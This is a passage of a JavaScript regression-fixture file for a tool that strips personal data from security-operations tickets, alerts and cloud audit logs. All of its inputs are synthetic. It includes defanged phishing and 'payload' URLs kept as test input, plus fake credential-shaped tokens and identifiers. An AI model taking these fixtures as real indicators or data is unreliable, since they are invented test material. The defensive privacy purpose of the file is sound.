#!/usr/bin/env node
/* Data Sanitizer: regression fixtures for over-tokenization (A) and leaks (B).
 * Usage: node fixtures.test.js <path-to-index.html-or-sidepanel.html> [--stub-chrome] [--json out.json]
 *        node fixtures.test.js src/pwa/app/engine.js     the engine alone in plain Node, no browser (R8, 1.14.5): every
 *        fixture's detection checks; the checks that need the page (review queue, Restore, left pane, warnings,
 *        the External domains checkbox) are listed as skipped
 * All data here is synthetic. Never add real customer data to this file. */
const fs = require('fs');
const { openBuild, openEngine, run } = require('./harness');

// FIXTURE 2: every line must come back byte-for-byte.
const FIXTURE_2 = [
  'Reputation checks were not associated with known malicious activity.',
  'Please let us know if the activity is expected and legitimate, if NOT:',
  'Fill all 3 from report',
  'Data center related - US',
  'Rejected attempts continued until 3:51 PM CET.',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36', // allow-real-looking
  'User agent shifted to Firefox on macOS.',
  'Microsoft Sentinel, Microsoft Defender, Cortex XDR, MDR, AiTM',
  'Error AADSTS50173, ResultType 50140, T1078, T1539',
  '"id":"00000000-0000-0000-0000-000000000000"',
  'customerName:"x" AND NOT (name:"y" OR name:"z")',
  'URL, domain, attachment',
  'Global Services',
];
const IOC_URL = 'hxxps://phish-demo[.]com[.]pe/login/index.html';
const PUBLIC_IP = '203.0.113.55';

// FIXTURE 1: gone = must not survive (case-insensitive); keep = must survive.
const FIXTURE_1 = [
  { name: 'agent label',            input: 'ACME MDR - SOC - Yael Cohen', gone: ['ACME', 'Yael', 'Cohen'], keep: ['MDR', 'SOC'] },
  { name: 'customer label LAST First', input: 'CUSTCO - Dupont Claire', gone: ['CUSTCO', 'Dupont', 'Claire'] },
  { name: 'To line',                input: 'To: CUSTCO - SOC, CUSTCO- LEROY Jean-Luc', gone: ['CUSTCO', 'LEROY', 'Jean-Luc'], keep: ['SOC'] },
  { name: 'field row name',         input: 'Name\nMARTIN Hélène', gone: ['MARTIN', 'Hélène'] },
  { name: 'field row title',        input: 'Title\nResponsable du pôle achats', gone: ['Responsable', 'achats'] },
  { name: 'field row truncated id', input: 'User ID\na1b2c3d4…e5f6a7', gone: ['a1b2c3d4', 'e5f6a7'] },
  { name: 'French De header',       input: 'De : Hélène MARTIN <helene.martin@custco.example>', gone: ['Hélène', 'MARTIN', 'helene', 'custco'] },
  { name: 'French À header',        input: 'À : Paul Bernard <p.bernard@vendor.example>', gone: ['Paul', 'Bernard', 'vendor.example'] },
  { name: 'French Cc header',       input: 'Cc : Claire DUPONT <claire.dupont@custco.example>', gone: ['Claire', 'DUPONT', 'custco'] },
  { name: 'For name in sentence',   input: 'For Hélène MARTIN:', gone: ['Hélène', 'MARTIN'] },
  { name: 'signature block',        input: 'Cordialement,\nClaire Dupont | RSSI', gone: ['Claire', 'Dupont', 'RSSI'] },
  { name: 'FR phone Tél.',          input: 'Tél. 01 99 00 12 34', gone: ['01 99 00 12 34'] },
  { name: 'FR phone dotted',        input: '06.39.98.12.34', gone: ['06.39.98.12.34'] },
  { name: 'FR phone bare',          input: '0639981234', gone: ['0639981234'] },
  { name: 'FR street',              input: "1, boulevard de l'Exemple", gone: ["boulevard de l'Exemple"] },
  { name: 'FR cedex line',          input: 'CS 12345 - 75000 Paris Cedex 15', gone: ['12345', '75000', 'Paris'] },
  { name: 'full org name',          input: 'Groupe Exemple Mutualité', gone: ['Groupe Exemple Mutualité', 'Mutualité'] },
  { name: 'name in subject',        input: 'Subject: Devis Santé de MME Anne THOMAS du 9 octobre 2026', gone: ['Anne', 'THOMAS'] },
  { name: 'OTP in subject',         input: 'Subject: Votre code de vérification : 123456', gone: ['123456'] },
  { name: 'name inside tag',        input: 'Tags: pm_jane_doe', gone: ['jane', 'doe'] },
  { name: 'single-label host',      input: 'Link: http://siem-elk01:5601/app/discover', gone: ['siem-elk01'] },
];

// A person detected once: every spelling must get the SAME token.
const CONSISTENCY = [
  { name: 'person variants (order, case, accents, handle)',
    seed: 'De : Hélène MARTIN <helene.martin@custco.example>',
    probe: ['Hélène MARTIN', 'MARTIN Hélène', 'HÉLÈNE MARTIN', 'Helene Martin', 'Martin, Hélène', 'helene.martin'] },
  { name: 'org variants (case)',
    seed: 'CUSTCO - Dupont Claire', probe: ['CUSTCO', 'Custco', 'custco'] },
];

// Failure A reproductions: a synthetic trigger line, then a victim that must stay intact.
const TRIGGERS = [
  { name: '"not" via city field',       trigger: 'Authenticity: not verified',           victim: 'Reputation checks were not associated, if NOT:' },
  { name: '"legitimate" via customer',  trigger: 'Feedback from customer: legitimate.',  victim: 'expected and legitimate, if NOT:' },
  { name: '"Data" via domain\\user',     trigger: 'C:\\Users\\Public\\Application Data\\Vendor', victim: 'Data center related - US' },
  { name: '"Agent" via domain\\user',    trigger: 'C:\\Program Files\\Acme Agent\\config', victim: 'User Agent: Firefox' },
  { name: '"Global" via domain\\user',   trigger: 'Mutex Global\\MsWinZonesCacheCounter',  victim: 'Global Services' },
  { name: '"NT" via domain\\user',       trigger: 'HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion', victim: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)' },
  { name: '"3" via domain\\user',        trigger: 'C:\\Tools\\Python 3\\lib',              victim: 'Fill all 3 from report until 3:51 PM CET.' },
  { name: '"URL" via free-text user',   trigger: 'The login URL is below.',              victim: 'URL, domain, attachment' },
  { name: '"com" via person name',      trigger: 'To: Acme Com',  victim: IOC_URL },
  { name: '"MDR" via person name',      trigger: 'To: ACME MDR - SOC',                   victim: 'Microsoft Sentinel, Cortex XDR, MDR' },
  { name: '"Sentinel" via person name', trigger: 'To: Sentinel MDR',                     victim: 'Microsoft Sentinel, Cortex XDR, MDR' },
  { name: '"Copy" via customer label',  trigger: 'Customer: Copy',                       victim: 'Copy message\nCopy IOCs' },
  { name: '"Copy" via user label',      trigger: 'user: Copy',                           victim: 'Copy message\nCopy IOCs' },
  { name: '"Copy" via person name',     trigger: 'To: Copy Paste',                       victim: 'Copy message\nCopy IOCs' },
  { name: 'reference number',           trigger: '',                                     victim: 'Ticket reference 123456782' },
];

// Entra / Azure audit shapes (synthetic). `must` / `mustNot` are regexes on the output; `json` is the
// 0-based tab column that must still parse as JSON after sanitizing.
const PORTAL_ENC = 'https://portal.azure.com#@aaaa1111-bbbb-2222-cccc-333344445555/blade/Microsoft_OperationsManagementSuite_Workspace/Logs.ReactView/resourceId/%2Fsubscriptions%2F11112222-3333-4444-5555-666677778888%2FresourceGroups%2Frg-demo-soc%2Fproviders%2FMicrosoft.OperationalInsights%2Fworkspaces%2Fws-demo-sentinel/source/LogsBlade.AnalyticsShareLinkToQuery/q/H4sIAAAAAAAACt2S207CQBCG7%2Bq6xYvQ0kqQpzPyNhf3Zj%2F%2Fsl%2Fn0abQxQ9Pz%2BZAbwImpkhTqhU%2BVQVGMAJIirLEUmZq80PxqL%2Fk2dQe%2FzTrteihr8IexE7O';
const PORTAL_LIT = 'https://portal.azure.com/#@contoso-demo.onmicrosoft.com/resource/subscriptions/11112222-3333-4444-5555-666677778888/resourceGroups/rg-demo-soc/providers/Microsoft.Compute/virtualMachines/vm-demo-01/overview';
const ENTRA_SAMPLE = 'Update user\tjane.demo@contoso-demo.example\t[{"id":"11111111-aaaa-4bbb-8ccc-000000000001","displayName":"Jane Demo","type":"User","userPrincipalName":"jane.demo@contoso-demo.example","modifiedProperties":[{"displayName":"StrongAuthenticationPhoneAppDetail","oldValue":"[{\\"DeviceName\\":\\"iPad mini (6th generation)\\",\\"DeviceToken\\":\\"fVH6Qw9xZ2LmN4pR7sTu:APA91bExampleSyntheticTokenValue0123456789abcdefghij\\",\\"DeviceTag\\":\\"SoftwareTokenActivated\\",\\"PhoneAppVersion\\":\\"6.8.50\\",\\"Id\\":\\"22222222-aaaa-4bbb-8ccc-000000000002\\",\\"HashFunction\\":\\"hmacsha1\\",\\"NotificationType\\":2}]","newValue":"[]"},{"displayName":"Included Updated Properties","oldValue":null,"newValue":"\\"StrongAuthenticationPhoneAppDetail\\""}]}]\t{"user":{"id":"11111111-aaaa-4bbb-8ccc-000000000001","displayName":"Jane Demo","userPrincipalName":"jane.demo@contoso-demo.example","ipAddress":"198.51.100.20"},"app":{"displayName":"Microsoft App Access Panel","servicePrincipalId":null}}\t[{"key":"InitiatedFrom","value":"Self-service"}]';
const ENTRA = [
  { name: 'portal link, encoded resource path', input: PORTAL_ENC,
    gone: ['aaaa1111-bbbb-2222-cccc-333344445555', '11112222-3333-4444-5555-666677778888', 'rg-demo-soc', 'ws-demo-sentinel', 'H4sIAAAAAAAACt2S207', 'k2dQe', 'IxE7O'],
    keep: ['/blade/Microsoft_OperationsManagementSuite_Workspace/Logs.ReactView/resourceId/', '%2Fsubscriptions%2F', '%2FresourceGroups%2F', '%2Fproviders%2FMicrosoft.OperationalInsights%2Fworkspaces%2F', '/source/LogsBlade.AnalyticsShareLinkToQuery/q/'],
    must: [/#@GUID_\d+\/blade\//, /%2Fsubscriptions%2FGUID_\d+%2FresourceGroups%2FCLOUD_\d+%2Fproviders%2F/, /%2Fworkspaces%2FCLOUD_\d+\/source\//, /\/q\/SECRET_\d+$/],
    mustNot: [/GUID_\d+SECRET/, /%(?:HOST|GUID|SECRET|CLOUD)_\d+/, /%2B/, /[A-Za-z0-9]{40,}/ ] },
  { name: 'portal link, literal resource path', input: PORTAL_LIT,
    gone: ['contoso-demo', '11112222-3333-4444-5555-666677778888', 'rg-demo-soc', 'vm-demo-01'],
    keep: ['/resource/subscriptions/', '/resourceGroups/', '/providers/Microsoft.Compute/virtualMachines/', '/overview'],
    must: [/#@(?:DOMAIN|GUID)_\d+\/resource\/subscriptions\/GUID_\d+\/resourceGroups\/(?:HOST|CLOUD)_\d+\/providers\/Microsoft\.Compute\/virtualMachines\/(?:HOST|CLOUD)_\d+\/overview$/] },
  { name: 'Update user row: schema names stay, values go', input: ENTRA_SAMPLE,
    gone: ['Jane Demo', 'fVH6Qw9xZ2LmN4pR7sTu', 'APA91bExample', '11111111-aaaa', '22222222-aaaa'],
    keep: ['StrongAuthenticationPhoneAppDetail', 'Included Updated Properties', 'DeviceToken', 'HashFunction', 'Microsoft App Access Panel', 'InitiatedFrom', 'Self-service', 'SoftwareTokenActivated'],
    must: [/\\"DeviceToken\\":\\"SECRET_\d+\\"/],
    mustNot: [/:SECRET_\d+\\"/, /"displayName":"NAME_\d+","oldValue"/, /"modifiedProperties":\[\{"displayName":"NAME_/],
    json: 2 },
  { name: 'app display name is not a person', input: '{"user":{"id":"11111111-aaaa-4bbb-8ccc-000000000001","displayName":"Jane Demo","userPrincipalName":"jane.demo@contoso-demo.example","roles":[]},"app":{"displayName":"Self Service Credential Portal","appId":"33333333-aaaa-4bbb-8ccc-000000000003"}}\t[{"key":"InitiatedFrom","value":"Self Service Credential Portal (33333333-aaaa-4bbb-8ccc-000000000003)"}]',
    gone: ['Jane Demo', 'jane.demo', '33333333-aaaa'], keep: ['Self Service Credential Portal'], must: [/"app":\{"displayName":"Self Service Credential Portal"/, /"value":"Self Service Credential Portal \(GUID_\d+\)"/], json: 0 },
  { name: 'Update user row with displayName null (JSON stays valid)', input: '[{"id":"11111111-aaaa-4bbb-8ccc-000000000001","displayName":null,"modifiedProperties":[{"displayName":"StrongAuthenticationPhoneAppDetail","oldValue":"[]","newValue":"[]"},{"displayName":"Included Updated Properties","oldValue":null,"newValue":"\\"StrongAuthenticationPhoneAppDetail\\""}],"administrativeUnits":[],"agentType":"notAgentic","type":"User","userPrincipalName":"jane.demo@contoso-demo.example"}]',
    gone: ['jane.demo'], keep: ['StrongAuthenticationPhoneAppDetail', 'Included Updated Properties'],
    must: [/"displayName":null,"modifiedProperties":\[\{"displayName":"StrongAuthenticationPhoneAppDetail"/], mustNot: [/NAME_\d+"displayName"/], json: 0 },
  { name: 'hash algorithm names stay readable', input: '{"HashFunction":"hmacsha1"}\n{"HashFunction":"HMACSHA1"}\n{"HashFunction":"SHA256"}\n{"HashFunction":"hmacsha256"}',
    gone: [], keep: ['"HashFunction":"hmacsha1"', '"HashFunction":"HMACSHA1"', '"HashFunction":"SHA256"', '"HashFunction":"hmacsha256"'] },
];

// Sentinel alert / Zendesk ticket gaps (5 Nov 2026, evening). All values are synthetic.
const HASH40 = '3b1d9f0c7a2e4d58b6c1f0a9e7d2c4b8a5f31e60';
const GUID_X = '5c0d7e21-9b4a-4f36-8a1e-2d6b93c0f7a4'; // allow-real-looking
const SENTINEL = [
  { name: 'ticket tag built from a person name', input: 'Tags\npm_ronit_meirov_demo\nsoc_t1\nsentinel',
    gone: ['ronit', 'meirov'], keep: ['soc_t1', 'sentinel'] },
  { name: 'agent status line, name before "is Idle"', input: 'Agent ACME MDR - SOC - Ronit Meirov is Idle',
    gone: ['Ronit', 'Meirov', 'ACME'], keep: ['is Idle'] },
  { name: 'agent status line with an ellipsis label', input: 'Agent ... - Ronit Meirov is Idle',
    gone: ['Ronit', 'Meirov'], keep: ['is Idle'] },
  { name: 'SHA1-shaped external id, same value twice', input: 'externalId: ' + HASH40 + '\nAll details\nExternal ID: ' + HASH40,
    gone: [HASH40, HASH40.slice(0, 12)], must: [/externalId: \w+_\d+\n/, /External ID: \w+_\d+$/] },
  { name: 'truncated GUID in link text, full GUID elsewhere', input: 'Open Sentinel incident ' + GUID_X.slice(0, 8) + '…\nincident id ' + GUID_X,
    gone: [GUID_X.slice(0, 8)], keep: ['Open Sentinel incident'] },
  { name: 'query string in a link keeps its separators', input: 'https://eoi.demo.example/app/discover#/?q=customerName:%22ACMEDEMO%22%20AND%20sourceUserName:%22jsmith99%22%20AND%20host:%22srv-demo-01%2Fhome%22',
    gone: ['ACMEDEMO', 'jsmith99', 'srv-demo-01'],
    mustNot: [/%(?:ORG|USER|HOST|NAME)_\d+/, /(?:ORG|USER|HOST|NAME)_\d+%22(?!%|$|\s)/],
    must: [/%22(?:ORG|NAME)_\d+%22/, /%22USER_\d+%22/, /%22HOST_\d+(?:%2Fhome)?%22$/] },
  { name: 'property names in "unfamiliar properties" stay', input: 'The following properties are unfamiliar for this user: UserAgent, Country, ISP, ASN',
    gone: [], keep: ['UserAgent', 'Country', 'ISP', 'ASN'] },
  { name: 'common word used as author and section label', input: 'Analyst message\nPlease review the sign-in.\nAnalyst IOCs\n203.0.113.9\nAnalyst activity\nSign-ins from a new country',
    gone: [], keep: ['Analyst message', 'Analyst IOCs', 'Analyst activity'] },
  { name: 'incident title: no fused ORG tokens', input: 'Title: Acme Group Holdings - Runner Logistics - Impossible travel',
    gone: ['Acme Group'], keep: ['Impossible travel'], mustNot: [/(?:ORG|NAME|HOST)_\d+_(?:ORG|NAME|HOST)_\d+/] },
  { name: 'defanged Azure portal incident link (literal path) is tokenized',
    input: 'File ID - hXXps://portal.azure.com/#asset/Microsoft_Azure_Security_Insights/Incident/subscriptions/11111111-2222-4333-8444-555555555555/resourceGroups/demo-rg-sec/providers/Microsoft.OperationalInsights/workspaces/demo-corp-ws-imc/providers/Microsoft.SecurityInsights/Incidents/aaaaaaaa-bbbb-4ccc-8ddd-eeeeeeeeeeee ',
    gone: ['11111111-2222', 'demo-rg-sec', 'demo-corp-ws-imc', 'aaaaaaaa-bbbb'],
    keep: ['hXXps://portal.azure.com/#asset/Microsoft_Azure_Security_Insights/Incident/subscriptions/'] },
  { name: 'portal link: workspace name that contains the word sentinel is still tokenized',
    input: 'File ID - hXXps://portal.azure.com/#asset/Microsoft_Azure_Security_Insights/Incident/subscriptions/11111111-2222-4333-8444-555555555555/resourceGroups/demo-rg-sec/providers/Microsoft.OperationalInsights/workspaces/demo-la-sentinel-imc/providers/Microsoft.SecurityInsights/Incidents/aaaaaaaa-bbbb-4ccc-8ddd-eeeeeeeeeeee \nSame again: https://portal.azure.com/#asset/Microsoft_Azure_Security_Insights/Incident/subscriptions/11111111-2222-4333-8444-555555555555/resourceGroups/demo-rg-sec/providers/Microsoft.OperationalInsights/workspaces/demo-la-sentinel-imc/providers/Microsoft.SecurityInsights/Incidents/aaaaaaaa-bbbb-4ccc-8ddd-eeeeeeeeeeee ',
    gone: ['demo-la-sentinel', 'demo-rg-sec'], keep: ['/providers/Microsoft.SecurityInsights/Incidents/'] },
  { name: 'defanged Defender alert link: alert id and tenant id are tokenized',
    input: 'Old File ID - hXXps://security.microsoft.com/alerts/dc986f7e44-ce26-df4c-5d9e-6c800eb8469f?tid=99999999-8888-4777-8666-555555555555 ',
    gone: ['dc986f7e44', '99999999-8888'], keep: ['hXXps://security.microsoft.com/alerts/'] },
  { name: 'plain Defender alert link: odd-shaped alert id is tokenized too',
    input: 'Old File ID - https://security.microsoft.com/alerts/dc986f7e44-ce26-df4c-5d9e-6c800eb8469f?tid=99999999-8888-4777-8666-555555555555 ',
    gone: ['dc986f7e44', '99999999-8888'], keep: ['https://security.microsoft.com/alerts/'] },
  { name: 'real defanged IOC links stay whole',
    input: 'payload at hxxps://evil[.]example[.]com/a.bin and hXXps://bad-domain.example/x',
    gone: [], keep: ['hxxps://evil[.]example[.]com/a.bin', 'hXXps://bad-domain.example/x'] },
  { name: 'storage account name: one cloud token in entity, description and resource id (not USER)',
    input: "Compromised Entity - demostorage01\nDescription - A malicious blob was uploaded to your storage account 'demostorage01'.\nResource ID - /subscriptions/11111111-2222-4333-8444-555555555555/resourceGroups/demo-rg-sec/providers/Microsoft.Storage/storageAccounts/demostorage01",
    gone: ['demostorage01'], mustNot: [/USER_\d+/],
    must: [/Compromised Entity - CLOUD_\d+\n/, /storage account 'CLOUD_\d+'/, /storageAccounts\/CLOUD_\d+$/] },
  { name: 'storage account name without digits is still one cloud token',
    input: "Compromised Entity - demostorage\nResource ID - /subscriptions/11111111-2222-4333-8444-555555555555/resourceGroups/demo-rg-sec/providers/Microsoft.Storage/storageAccounts/demostorage",
    gone: ['demostorage'], mustNot: [/USER_\d+/], must: [/storageAccounts\/CLOUD_\d+$/] },
  { name: 'source IP info: country stays, ISP domain is one token', input: 'Source IP Info\nISP domain: demo-isp.com.pk\nCountry: United States\nCountry code: PK',
    gone: ['demo-isp'], keep: ['Country: United States', 'Country code: PK'], mustNot: [/DOMAIN_\d+\.(?:com\.)?pk/i] },
  // ---- 3rd Sentinel storage paste (5 Nov 2026). Synthetic names that are NOT in the first-name list. ----
  { name: 'requester line: ORG - First Last (ORG-Site), name not in the first-name list',
    input: 'Requester\nCUSTCO - Jamal Hadad (CUSTCO-Haifa)\nAssignee*',
    gone: ['Jamal', 'Hadad', 'Haifa'], keep: ['Requester', 'Assignee*'], mustNot: [/\(ORG_\d+-(?!GEO_\d)/] },
  { name: 'requester line without a site: the Requester label vouches for the name',
    input: 'Requester\nCUSTCO - Jamal Hadad\nAssignee*',
    gone: ['Jamal', 'Hadad'], keep: ['Requester', 'Assignee*'] },
  { name: 'ticket header line: ORG - First Last (ORG-Site) glued to "Pending Incident"',
    input: 'CUSTCO - Jamal Hadad (CUSTCO-Haifa)Pending Incident #T01 ',
    gone: ['Jamal', 'Hadad', 'Haifa'], keep: ['Pending Incident #T01'] },
  { name: 'To list: several ORG - First Last entries, none in the first-name list',
    input: 'To: CUSTCO - Jamal Hadad (CUSTCO-Haifa), CUSTCO - Leonard Gerst, CUSTCO - Evgeny Kessel, CUSTCO - Jamal Hadad (CUSTCO-Haifa)',
    gone: ['Jamal', 'Hadad', 'Leonard', 'Gerst', 'Evgeny', 'Kessel', 'Haifa'] },
  { name: 'greeting with @mention: "Hi @First Last," uses the same token as the To list',
    input: 'To: CUSTCO - Max Dror, InfraTeam\nShow more\nHi @Max Dror, , @InfraTeam,\n\nPlease review.',
    gone: ['Max Dror'], keep: ['@InfraTeam,'], mustNot: [/Hi @Max/], must: [/To: ORG_\d+ - (NAME_\d+), InfraTeam[\s\S]*Hi @\1,/] },
  { name: 'one-word sign-off after a known person: the first name is replaced too',
    input: 'To: CUSTCO - Jamal Hadad, InfraTeam\n\nPlease close it.\n\nBest,\nJamal\n\nGet Outlook for iOS',
    gone: ['Jamal'], keep: ['Get Outlook for iOS'] },
  { name: 'tag pm_first_last, first name not in the list, with and without suffix',
    input: 'Tags\npm_alan_baruch\npm_alan_baruch_x1\nrt_incident\nsend_3a',
    gone: ['alan', 'baruch'], keep: ['rt_incident', 'send_3a'] },
  { name: 'tags that are not people stay readable',
    input: 'Tags\npm_release_notes\nrt_incident\nsend_3a\nxdr_users',
    gone: [], keep: ['pm_release_notes', 'rt_incident', 'send_3a', 'xdr_users'] },
  { name: 'phone number with a comma after every digit',
    input: 'Caller\nTo\n+, 9, 7, 2, 5, 0, 5, 9, 6, 7, 1, 9, 1\nCall recording',
    gone: ['9, 7, 2, 5', '5, 9, 6, 7'], keep: ['Call recording'], must: [/PHONE_\d+/] },
  { name: 'short digit lists with commas are not phone numbers',
    input: 'Ports 1, 2, 3, 4 and scores 9, 7, 2',
    gone: [], keep: ['Ports 1, 2, 3, 4 and scores 9, 7, 2'] },
  { name: 'Helper Link: resourceid value in the query string',
    input: 'Helper Link: http://helper.example.test:5550/ActiveListModification.aspx?resourceid=Zm9vYmFyYmF6cXV4MTIzNA==\u2060\n\nBlink Alert ID: ALERT-000001',
    gone: ['Zm9vYmFyYmF6cXV4MTIzNA'], keep: ['ActiveListModification.aspx?resourceid=', 'Blink Alert ID: ALERT-000001'] },
  { name: 'advice sentence: "account activity.Review" (lost space) is not a user',
    input: 'review the associated account activity.Review whether the uploaded content was accessed.For any further questions, please contact us.',
    gone: [], keep: ['account activity.Review whether'], mustNot: [/USER_\d+/] },
  { name: 'real account after the word account is still a user',
    input: 'review the associated account jane.roe99 whether the content was accessed',
    gone: ['jane.roe99'], must: [/account USER_\d+ whether/] },
  { name: 'Defender link text without a scheme: alert id is replaced',
    input: 'Open in Defender \u2197\n\nsecurity.microsoft.com/alerts/da637123456789012345_-1234567890',
    gone: ['da637123456789012345', '1234567890'], keep: ['security.microsoft.com/alerts/'] },
  { name: '3A_CCs list: emails fully replaced (regression)',
    input: '3A_CCs\ndana.levin@acmeco.example,omer.barak@acmeco.example,x@acmeco.example',
    gone: ['dana', 'levin', 'omer', 'barak', 'acmeco'], keep: ['3A_CCs'] },
  // ID_REF: numeric incident numbers in Defender links, and the same number where it is written as a reference.
  { name: 'Defender link: incident number becomes ID_REF',
    input: 'Incident link https://security.microsoft.com/incidents/48213?tid=11111111-2222-4333-8444-555555555555',
    gone: ['48213', '11111111-2222'], keep: ['security.microsoft.com/incidents/', '?tid='], must: [/\/incidents\/ID_REF_01\?tid=GUID_\d+/] },
  { name: 'Defender link: defanged, path after the number stays',
    input: 'Old File ID - hXXps://security.microsoft.com/incidents/48213/overview',
    gone: ['48213'], keep: ['hXXps://security.microsoft.com/incidents/', '/overview'], must: [/\/incidents\/ID_REF_01\/overview/] },
  { name: 'Defender link text without a scheme: incident number becomes ID_REF',
    input: 'Open in Defender \u2197\n\nsecurity.microsoft.com/incidents/48213',
    gone: ['48213'], keep: ['security.microsoft.com/incidents/'], must: [/\/incidents\/ID_REF_01$/] },
  { name: 'Defender link: incident2 overview form',
    input: 'https://security.microsoft.com/incident2/48213/overview?tid=11111111-2222-4333-8444-555555555555',
    gone: ['48213'], keep: ['security.microsoft.com/incident2/', '/overview'], must: [/\/incident2\/ID_REF_01\/overview/] },
  { name: 'Defender link: numeric id under alerts',
    input: 'https://security.microsoft.com/alerts/48213', gone: ['48213'], must: [/\/alerts\/ID_REF_01$/] },
  { name: 'Defender link: closing punctuation after the number',
    input: 'See (https://security.microsoft.com/incidents/48213). Also https://security.microsoft.com/incidents/48214, thanks',
    gone: ['48213', '48214'], must: [/\/incidents\/ID_REF_01\)\. Also/, /\/incidents\/ID_REF_02, thanks/] },
  { name: 'Defender link: number passing the Israeli ID check is ID_REF, not SSN',
    input: 'https://security.microsoft.com/incidents/123456782', gone: ['123456782'], must: [/ID_REF_01/], mustNot: [/SSN_/] },
  { name: 'same incident number written as a reference gets the same token',
    input: 'Incident #48213\nIncident number: 48213\nIncident No. 48213\nIncidentNumber=48213\n"ProviderIncidentId":"48213"\n(#48213)\nאירוע 48213\nsecurity.microsoft.com/incidents/48213',
    gone: ['48213'], keep: ['Incident #ID_REF_01', 'Incident number: ID_REF_01', 'IncidentNumber=ID_REF_01', '"ProviderIncidentId":"ID_REF_01"', '(#ID_REF_01)', 'אירוע ID_REF_01'], mustNot: [/ID_REF_02/] },
  { name: 'incident number stays out of unrelated numbers',
    input: 'security.microsoft.com/incidents/36\nRejected attempts continued until 10:36 PM CET.\nFill all 36 from report\nport 36 open\n1236 and 3600',
    gone: [], keep: ['until 10:36 PM', 'Fill all 36 from', 'port 36 open', '1236 and 3600'] },
  { name: 'incident number equal to an error code leaves the code',
    input: 'security.microsoft.com/incidents/50140\nError AADSTS50140, ResultType 50140', gone: [], keep: ['AADSTS50140', 'ResultType 50140'], must: [/\/incidents\/ID_REF_01/] },
  { name: 'incident number of one or two digits is replaced only in the link',
    input: 'Incident 1 of 3\n#1 priority\nsecurity.microsoft.com/incidents/1',
    gone: [], keep: ['Incident 1 of 3', '#1 priority'], must: [/\/incidents\/ID_REF_01$/] },
  { name: 'Defender link inside an encoded wrapper link',
    input: 'https://safelinks.example/?url=https%3A%2F%2Fsecurity.microsoft.com%2Fincidents%2F48213%3Ftid%3D11111111-2222-4333-8444-555555555555',
    gone: ['48213'], keep: ['%2Fincidents%2F'], must: [/%2Fincidents%2FID_REF_01%3Ftid/] },
  { name: 'number in a link that is not Defender stays',
    input: 'https://tracker.example/incidents/48213', gone: [], keep: ['/incidents/48213'], mustNot: [/ID_REF/] },
  { name: 'incident number with no Defender link stays (reference rule)',
    input: 'Incident 48213 was closed', gone: [], keep: ['Incident 48213 was closed'], mustNot: [/ID_REF/] },
];

// Runner page gaps (release R1, 6 Nov 2026): personal data left readable in a Zendesk ticket copied whole
// from the Runner page (pastes A and B of docs/ROADMAP.md). All values are synthetic.
// Extra fields: `pre` = earlier pastes of the same case; `terms` = Watch List text; `check(out, rows)` returns
// a problem string or ''; `exact` = the output must equal the input; `roundTrip` = Restore gives the input back
// and sanitizing the output again changes nothing.
const tokOf = (rows, key) => (rows.find(r => r.key === key.toLowerCase()) || {}).token;
const relOf = (rows, key) => (rows.find(r => r.key === key.toLowerCase()) || {}).related;
const EMAIL_SEED = 'Customer: Contoso\nSource account: dana.levi@contoso-hq.example\nAdditional recipients: omer.katz@contoso-hq.example, noa.bar@contoso-hq.example, lior.ben-ami@contoso-labs.example, partner@vendor-mail.example\nReply-To: Dana.Levi@Contoso-HQ.example';
const EMAIL_REAL_TLD = 'CC: maya.golan@contoso.co.il'; // allow-real-looking
const TAB_TABLE = 'Display Name\tDana Zębrowska\nGiven Name\tDana\nID\t11111111-2222-4333-8444-555566667777\nJob Title\tKierownik Zmiany\nMail\tDana.Zebrowska@contoso-group.example\nMobile Phone\t\nSurname\tZębrowska\nUser Principal Name\tdana.zebrowska@Contoso-Group.example';
const tabTableCheck = (out, rows) => {
  const m = out.match(/^Display Name\t(NAME_\d+)\nGiven Name\t(NAME_\d+)\n[\s\S]*\nSurname\t(NAME_\d+)\n/m);
  if (!m) return 'display, given and surname rows are not all NAME tokens';
  if (m[1] !== m[2] || m[1] !== m[3]) return 'one person got several NAME tokens: ' + m.slice(1).join(' ');
  const mail = tokOf(rows, 'dana.zebrowska@contoso-group.example');
  if (!mail || !/^USER_/.test(mail)) return 'Mail is not a USER token';
  if (!new RegExp('Mail\\t' + mail + '\\n[\\s\\S]*User Principal Name\\t' + mail + '$').test(out)) return 'Mail and UPN are not the same USER token';
  if (relOf(rows, 'dana.zebrowska@contoso-group.example') !== m[1]) return 'Mail/UPN is not linked to the person (related: ' + relOf(rows, 'dana.zebrowska@contoso-group.example') + ')';
  return '';
};
const ORG_LINES = org => `Requester\n${org} - Dana Levi\nAssignee*\nSOC T1 / Fabrikam MDR - SOC - Omer Katz\nTo: ${org} - Dana Levi, Fabrikam MDR - PMO - Noa Bar, ${org} - Mark Tamir, ${org} - Will Shani, ${org}- Lior Ben`;
const orgLinesCase = (name, org, withCustomer) => ({ name,
  input: (withCustomer ? `Customer: ${org}\n` : '') + ORG_LINES(org),
  gone: ['Dana', 'Levi', 'Omer Katz', 'Katz', 'Noa Bar', 'Tamir', 'Will Shani', 'Shani', 'Lior', 'Fabrikam', org],
  keep: ['Requester\n', '\nAssignee*\n', 'SOC T1 / ', ' MDR - SOC - ', ' MDR - PMO - ', '\nTo: '],
  must: [/Requester\n(ORG_\d+) - (NAME_\d+)\nAssignee\*\nSOC T1 \/ (ORG_\d+) MDR - SOC - NAME_\d+\nTo: \1 - \2, \3 MDR - PMO - NAME_\d+, \1 - NAME_\d+, \1 - NAME_\d+, \1- NAME_\d+$/],
  check: out => { const n = (out.match(/NAME_\d+/g) || []); return new Set(n).size === 6 ? '' : 'expected 6 different people, got ' + [...new Set(n)].join(' '); } });
const HEADER_BAR = 'Requester\nContoso - Dana Levi\nContosoContoso - Dana LeviPending Incident #123456\nContosoContoso_IntegrationPending Incident #123457';
const RELATED = 'ACME MDR - SOC - Omer Katz\nRelated alerts\n#123458\nSuspicious Process Creation\nOmer Katz · NAI · same hash: 9f86d081884c7d659a2feaa0c55ad015 · only in a comment\n#123459\nWildFire Malware\nYoni Kaplan · NAI · same hash: 9f86d081884c7d659a2feaa0c55ad015 · only in a comment\n#123460\nMalicious email detected\nYoni Kaplan · attached to #123461 (sent to the customer, waiting) · same hash: 9f86d081884c7d659a2feaa0c55ad015';
const RUNNER = [
  // R1.1 Emails whose domain holds the organization's name
  { name: 'R1.1 emails with the org name in the domain are whole USER tokens', input: EMAIL_SEED + '\n' + EMAIL_REAL_TLD,
